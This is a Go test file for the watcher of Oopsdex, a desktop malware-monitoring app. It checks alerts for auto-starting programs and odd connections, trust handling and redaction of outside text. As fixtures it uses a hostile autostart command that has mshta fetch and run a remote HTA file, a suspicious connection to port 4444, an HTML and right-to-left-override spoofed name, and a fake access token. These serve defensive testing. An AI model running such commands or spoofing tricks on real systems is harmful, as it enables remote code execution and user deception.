package watch

import (
	"context"
	"encoding/json"
	"errors"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/app/internal/notice"
	"github.com/ultradevx/oopsdex/app/internal/settings"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

// computer is a computer for the tests: what is on it, and what somebody sees of the app.
type computer struct {
	starts      []guard.Start
	unread      []string
	connections []guard.Connection
	startup     bool
	broken      error // of the start with the computer
	open        bool  // the window

	now     time.Time
	notices []string
	known   string
	watch   *Watch
}

func (c *computer) On() bool                { return c.startup }
func (c *computer) Mine(s guard.Start) bool { return s.Name == "Oopsdex" }
func (c *computer) Set(on bool) error {
	if c.broken == nil {
		c.startup = on
	}
	return c.broken
}

func newComputer(t *testing.T) *computer {
	t.Helper()
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	checks, err := handbook.LoadChecks(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	folder := t.TempDir()
	c := &computer{now: time.Date(2026, 3, 9, 14, 2, 0, 0, time.Local), known: filepath.Join(folder, "guard.json")}
	c.watch = New(Options{
		Computer: Computer{
			Starts:      func() ([]guard.Start, []string) { return c.starts, c.unread },
			Connections: func() ([]guard.Connection, []string) { return c.connections, nil },
			Extensions: func() []guard.Extension {
				return []guard.Extension{{ID: "maker.colours", Version: "1.2", Editor: "VS Code"}, {ID: "maker.file", Version: "3", Editor: "Cursor", FromFile: true}}
			},
		},
		Signs: signs, Checks: checks, Known: c.known, Startup: c, Program: "/opt/oopsdex",
		Settings: settings.Open(filepath.Join(folder, "app.json")),
		Notify: func(list ...notice.Notice) {
			for _, n := range list {
				c.notices = append(c.notices, n.Title)
			}
		},
		Changed: func() {},
		Visible: func() bool { return c.open },
		Tray:    func() bool { return true },
	})
	c.watch.now = func() time.Time { return c.now }
	return c
}

// first is the start of the app.
func (c *computer) first() {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	c.watch.Run(ctx)
}

// later is the next look at everything.
func (c *computer) later() {
	c.now = c.now.Add(30 * time.Second)
	c.watch.tick(0)
}

func (c *computer) wantNotices(t *testing.T, want ...string) {
	t.Helper()
	if !slices.Equal(c.notices, want) {
		t.Errorf("got the notifications %q, want %q", c.notices, want)
	}
	c.notices = nil
}

func (c *computer) wantTitle(t *testing.T, want string) View {
	t.Helper()
	v := c.watch.View()
	if v.Title != want {
		t.Errorf("the page says %q, want %q", v.Title, want)
	}
	return v
}

func start(name, command string) guard.Start {
	return guard.Start{Name: name, Command: command, Program: strings.Fields(command)[0], From: "HKCU Run"}
}

func talks(program, to string) guard.Connection {
	return guard.Connection{Program: program, Name: filepath.Base(program), Remote: netip.MustParseAddrPort(to)}
}

const bad = "mshta https://203.0.113.24/a.hta"

func TestFirstLook(t *testing.T) {
	c := newComputer(t)
	c.wantTitle(t, "Oopsdex is looking at your computer")
	c.starts = []guard.Start{start("Editor", "/opt/editor"), start("Oopsdex", "/opt/oopsdex --hidden")}
	c.unread = []string{"/etc/crontab"}
	c.first()
	v := c.wantTitle(t, "Oopsdex is watching")
	if v.Looked != "1 program that starts by itself and 2 editor extensions" {
		t.Errorf("looked at %q", v.Looked) // Oopsdex itself doesn't count
	}
	if !strings.Contains(v.Text, "no sign of malware. That doesn't mean that there is none") {
		t.Errorf("the text promises too much: %q", v.Text)
	}
	if len(v.Extensions) != 1 || v.Extensions[0] != (Extension{"maker.file 3", "Cursor"}) || !slices.Equal(v.Unread, c.unread) {
		t.Errorf("got %v and %v", v.Extensions, v.Unread)
	}
	c.wantNotices(t)
}

func TestFirstLookWithFinding(t *testing.T) {
	for _, open := range []bool{false, true} {
		c := newComputer(t)
		c.open = open
		c.starts = []guard.Start{start("Loader", bad)}
		c.first()
		if open { // the window shows it
			c.wantNotices(t)
		} else {
			c.wantNotices(t, "Look at Loader")
		}
		v := c.wantTitle(t, "One program wants to stay on your computer")
		if i := v.Items[0]; i.When == "" || strings.Contains(i.Says, "new") || i.Why == "" || i.Do == "" || i.Short == "" || i.Folder {
			t.Errorf("got %+v", i)
		}
	}
}

func TestNewPrograms(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Editor", "/opt/editor")}
	c.first()
	c.starts = append(c.starts, start("Chat", "/opt/chat"), start("Loader", bad), start("Oopsdex", "/opt/oopsdex --hidden"))
	c.later()
	c.wantNotices(t, "Chat starts by itself now", "Look at Loader")
	v := c.wantTitle(t, "One program wants to stay on your computer")
	if says := v.Items[0].Says; says != "starts by itself with the computer, and is new since 14:02" {
		t.Errorf("got %q", says)
	}
	if len(v.News) != 1 || v.News[0].Name != "Chat" || v.News[0].At != "14:02" {
		t.Errorf("got the news %+v", v.News)
	}

	c.starts[0] = start("Editor", "/opt/other")
	c.later()
	c.wantNotices(t, "Editor has another command now")

	c.starts = slices.Delete(c.starts, 2, 3) // somebody removed the loader
	c.later()
	c.wantTitle(t, "Oopsdex is watching")
	c.starts = append(c.starts, start("Loader", bad))
	c.later()
	c.wantTitle(t, "One program wants to stay on your computer")
}

// If the system can't answer for a place, nobody removed what is there.
func TestUnreadPlace(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	c.starts, c.unread = nil, []string{"HKCU Run"}
	c.later()
	c.wantTitle(t, "One program wants to stay on your computer")
}

func TestConnections(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.connections = []guard.Connection{
		talks("/opt/node", "104.16.24.34:443"), talks("/opt/node", "104.16.24.34:443"), talks("/opt/node", "192.168.1.44:631"),
		talks("/tmp/.x/run", "203.0.113.24:4444"), talks("/opt/chat", "[2606:4700::1]:443"),
	}
	c.watch.tick(1)
	c.wantNotices(t, "run is online")
	v := c.wantTitle(t, "One program in an unusual place is online")
	if says := v.Items[0].Says; says != "talked to 203.0.113.24:4444 at 14:02" {
		t.Errorf("got %q", says)
	}
	var names []string
	for _, p := range v.Programs {
		names = append(names, p.Name)
	}
	if !slices.Equal(names, []string{"run", "chat", "node"}) { // what somebody should look at is the first one
		t.Errorf("got the order %v", names)
	}
	if v.Programs[0].Item != v.Items[0].ID || v.Programs[0].Short == "" || v.Programs[1].Item != 0 {
		t.Errorf("got %+v", v.Programs)
	}
	if want := []Address{{"104.16.24.34", 443, 2, false}, {"192.168.1.44", 631, 1, true}}; !slices.Equal(v.Programs[2].Addresses, want) {
		t.Errorf("got %v, want %v", v.Programs[2].Addresses, want)
	}
	c.watch.tick(2)
	c.wantNotices(t) // once is enough
}

func TestKnow(t *testing.T) {
	program := filepath.Join(t.TempDir(), "run") // a temporary folder, so it is an unusual place
	if err := os.WriteFile(program, []byte("x"), 0o700); err != nil {
		t.Fatal(err)
	}
	c := newComputer(t)
	c.starts = []guard.Start{start("Run", program), start("Loader", bad)}
	c.connections = []guard.Connection{talks(program, "203.0.113.24:443")}
	c.first()
	v := c.wantTitle(t, "Look at these 2 programs") // that one starts by itself and is online is one thing
	at := slices.IndexFunc(v.Items, func(i Item) bool { return i.Name == "Run" })
	id := v.Items[at].ID
	if also := v.Items[at].Also; !slices.Equal(also, []string{"It also talked to 203.0.113.24:443 at 14:02."}) {
		t.Errorf("got %q", also)
	}
	if v.Programs[0].Item != id {
		t.Errorf("the page with the connections doesn't show it: %+v", v.Programs)
	}
	if got, err := c.watch.Program(id); got != program || err != nil || !v.Items[at].Folder {
		t.Errorf("got the file %q, %v", got, err)
	}
	if err := c.watch.Know(id); err != nil {
		t.Fatal(err)
	}
	v = c.wantTitle(t, "One program wants to stay on your computer") // the start of the same file is known, too
	if v.Items[0].Name != "Loader" {
		t.Errorf("got %+v", v.Items)
	}
	if err := c.watch.Know(id); err == nil {
		t.Error("no error for something that isn't there any more")
	}

	again := newComputer(t)
	again.watch.o.Known = c.known
	again.watch = New(again.watch.o)
	again.starts, again.connections = c.starts, c.connections
	again.first()
	again.wantNotices(t, "Look at Loader") // the next start of the app remembers it

	// "oopsdex guard --trust" in the meantime.
	other, err := guard.OpenKnown(c.known)
	if err != nil {
		t.Fatal(err)
	}
	c.watch.mu.Lock()
	loader := c.watch.items[0].Findings
	c.watch.mu.Unlock()
	if err := other.Add(loader...); err != nil {
		t.Fatal(err)
	}
	os.Chtimes(c.known, time.Time{}, time.Now().Add(time.Hour)) // the clock of the disk can be slow
	c.later()
	if v := c.wantTitle(t, "Oopsdex is watching"); !strings.Contains(v.Text, "except for programs that you know") {
		t.Errorf("it says that it found nothing: %q", v.Text)
	}
}

// Two commands of the same program are two things. Who knows one doesn't know the other.
func TestKnowOneCommand(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad), start("Other", "mshta https://203.0.113.25/b.hta")}
	c.first()
	v := c.wantTitle(t, "Look at these 2 programs")
	if err := c.watch.Know(v.Items[0].ID); err != nil {
		t.Fatal(err)
	}
	c.wantTitle(t, "One program wants to stay on your computer")
}

func TestBrokenKnown(t *testing.T) {
	c := newComputer(t)
	if err := os.WriteFile(c.known, []byte("{"), 0o600); err != nil {
		t.Fatal(err)
	}
	c.watch = New(c.watch.o)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	if v := c.watch.View(); v.Problem == "" || len(v.Items) != 1 {
		t.Errorf("got the problem %q and %d items", v.Problem, len(v.Items))
	}
}

func TestStop(t *testing.T) {
	c := newComputer(t)
	c.connections = []guard.Connection{talks("/opt/chat", "203.0.113.24:443")}
	c.first()
	c.watch.Stop(time.Hour)
	v := c.wantTitle(t, "Oopsdex doesn't look until 15:02")
	if !v.Stopped || len(v.Programs) > 0 {
		t.Errorf("got %+v", v)
	}
	c.starts = []guard.Start{start("Loader", bad)}
	c.later()
	c.wantNotices(t)
	c.now = c.now.Add(time.Hour)
	c.later() // the time is over
	select {
	case <-c.watch.again: // see Run
	default:
		t.Fatal("it doesn't look again")
	}
	c.later()
	c.wantNotices(t, "Look at Loader")
	if c.watch.Stopped() {
		t.Error("still stopped")
	}

	c.watch.Stop(24 * time.Hour)
	c.watch.Know(1)
	c.wantTitle(t, "Oopsdex doesn't look until 10 March, 15:03")
	c.watch.Start()
	c.wantTitle(t, "Oopsdex is watching")
}

func TestStartWithComputer(t *testing.T) {
	c := newComputer(t)
	c.first()
	if v := c.watch.View(); !v.Ask || v.Startup {
		t.Errorf("the first start doesn't ask: %+v", v)
	}
	c.broken = errors.New("the folder is read only")
	if err := c.watch.SetStartup(true); err == nil {
		t.Error("no error")
	}
	if !c.watch.View().Ask {
		t.Error("it doesn't ask again after an error")
	}
	c.broken = nil
	for _, on := range []bool{true, false} {
		if err := c.watch.SetStartup(on); err != nil {
			t.Fatal(err)
		}
		if v := c.watch.View(); v.Ask || v.Startup != on || c.watch.StartsWithComputer() != on {
			t.Errorf("%v: got %+v", on, v)
		}
		if saved := c.watch.o.Settings; !saved.Asked || (saved.Startup == "/opt/oopsdex") != on {
			t.Errorf("%v: saved %+v", on, saved)
		}
	}
}

// Without this, "oopsdex guard" would show the app: on Windows, it is in a folder of the user.
func TestTrustMyself(t *testing.T) {
	c := newComputer(t)
	me := start("Oopsdex", "/tmp/oopsdex --hidden")
	c.starts = []guard.Start{me}
	c.first()
	c.wantNotices(t)
	known, err := guard.OpenKnown(c.known)
	if err != nil {
		t.Fatal(err)
	}
	findings := me.Judge(c.watch.o.Signs)
	if len(findings) == 0 {
		t.Fatal("the test needs a finding")
	}
	for _, f := range findings {
		if !known.Has(f) {
			t.Errorf("%q isn't known", f.Why)
		}
	}
}

func TestClose(t *testing.T) {
	c := newComputer(t)
	if c.watch.MayClose() || !c.watch.View().Closing {
		t.Error("the first time, it doesn't say that Oopsdex stays")
	}
	c.watch.Stay()
	if c.watch.View().Closing || c.watch.MayClose() {
		t.Error("nobody read it, but it closes")
	}
	if !c.watch.MayClose() {
		t.Error("the second click on the cross doesn't close the window")
	}
	if !c.watch.MayClose() || !c.watch.o.Settings.Told {
		t.Error("it says it again")
	}
}

// Everything from outside is made ready before it goes to the page.
func TestTextFromOutside(t *testing.T) {
	c := newComputer(t)
	c.first()
	secret := "ghp_" + strings.Repeat("a1B2", 9)
	c.starts = []guard.Start{
		start("<img src=x>\u202etxt."+strings.Repeat("long", 50), "/tmp/x --token "+secret),
		start("Chat", "/opt/chat --token "+secret),
	}
	c.later()
	data, err := json.Marshal(c.watch.View())
	if err != nil {
		t.Fatal(err)
	}
	for _, never := range []string{secret, "\u202e", `\u202e`} {
		if strings.Contains(string(data), never) {
			t.Errorf("the page gets %q", never)
		}
	}
	name := []rune(c.watch.View().Items[0].Name)
	if len(name) != maxName || !strings.HasPrefix(string(name), "<img src=x>?txt.") {
		t.Errorf("got the name %q", string(name)) // the page shows HTML as text
	}
	if strings.Contains(strings.Join(c.notices, " "), "/tmp/x") {
		t.Errorf("a notification has a command: %q", c.notices)
	}
}

// Empty lists are [] and never null, because the page goes through them.
func TestNoNull(t *testing.T) {
	c := newComputer(t)
	for _, when := range []string{"before", "after"} {
		data, _ := json.Marshal(c.watch.View())
		if strings.Contains(string(data), "null") {
			t.Errorf("%s the first look: %s", when, data)
		}
		c.starts, c.connections = []guard.Start{start("Loader", bad)}, []guard.Connection{talks("/tmp/x", "203.0.113.24:443")}
		c.first()
	}
}

func TestOnThisComputer(t *testing.T) {
	file := filepath.Join(t.TempDir(), "x")
	if err := os.WriteFile(file, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	for program, want := range map[string]bool{
		file: true, filepath.Dir(file): false, file + "y": false, "x": false, "": false,
		`\\203.0.113.24\share\x.exe`: false, "//203.0.113.24/share/x.exe": false, `\\?\UNC\203.0.113.24\x.exe`: false,
	} {
		if got := onThisComputer(program); got != want {
			t.Errorf("%q: got %v", program, got)
		}
	}
}
